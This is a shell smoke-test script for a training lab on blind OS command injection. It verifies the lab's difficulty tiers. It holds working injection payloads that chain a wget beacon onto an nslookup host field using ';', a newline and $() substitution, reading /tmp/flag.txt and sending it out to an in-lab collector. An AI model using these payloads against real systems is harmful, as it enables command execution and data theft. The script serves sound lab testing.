# Smoke test for lab 17 — Blind OS Command Injection. Sourced by labs/smoke-test.sh.
#
# Pulsecheck runs `nslookup <host>` on the shell but returns NO command output (blind). Exfiltrate
# the flag (/tmp/flag.txt) out-of-band with an injected `wget` beacon to the in-lab collector
# (GET /collect on 127.0.0.1:3000 inside the box), then read it back from /api/collected. The host
# goes in a JSON body, so shell metacharacters need no URL-encoding.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no beacon → no flag).
#   medium: the low payload (`;`) is stripped → no chain → no beacon.
#   high:   the medium payload (newline) is stripped → no chain → no beacon.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab17_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}
# Schedule a (blind) monitor with the given JSON body (the injection is in the host field).
_monitor() { curl -s -b "$JAR" -o /dev/null -X POST "$1/api/monitor" -H 'content-type: application/json' --data "$2"; }
_collected() { curl -s -b "$JAR" "$1/api/collected"; }

# Exfil beacon (nslookup output is hidden, so send the flag to the collector). Per tier we vary how
# the beacon command is chained onto nslookup:
BLOW='{"host":"x; wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)"}'
BNL='{"host":"x\nwget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)"}'
BSUB='{"host":"x$(wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt))"}'

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)             _monitor "$B" "$BLOW" ;;   # ; command chain
    medium)          _monitor "$B" "$BNL"  ;;   # newline chain (; & stripped)
    high|impossible) _monitor "$B" "$BSUB" ;;   # $(…) command substitution (separators stripped)
  esac
  sleep 1
  _collected "$B" | _flag
}

smoke_block() { # base_url level — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium) _monitor "$B" "$BLOW" ;;   # low technique (;) → stripped → no beacon
    high)   _monitor "$B" "$BNL"  ;;   # medium technique (newline) → stripped → no beacon
  esac
  sleep 1
  _collected "$B" | _flag
}
